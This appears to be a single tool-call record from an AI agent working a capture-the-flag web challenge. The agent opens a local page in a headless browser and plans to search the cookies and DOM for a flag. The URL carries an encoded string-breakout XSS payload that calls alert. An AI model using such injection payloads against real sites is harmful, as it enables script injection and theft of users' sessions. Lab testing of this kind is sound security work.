# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 抓取成功payload页面cookie/DOM检索flag；若无则改查响应跳转","directly_call_identifier":"inspect_xss_page_state","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":8,"url":"http://127.0.0.1:32881/page?name=%5C%22%3Balert(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F"},"next_movements":[{"id":"obtain_flag","op":"doing"},{"id":"report_xss_risk","op":"doing"}]}
```

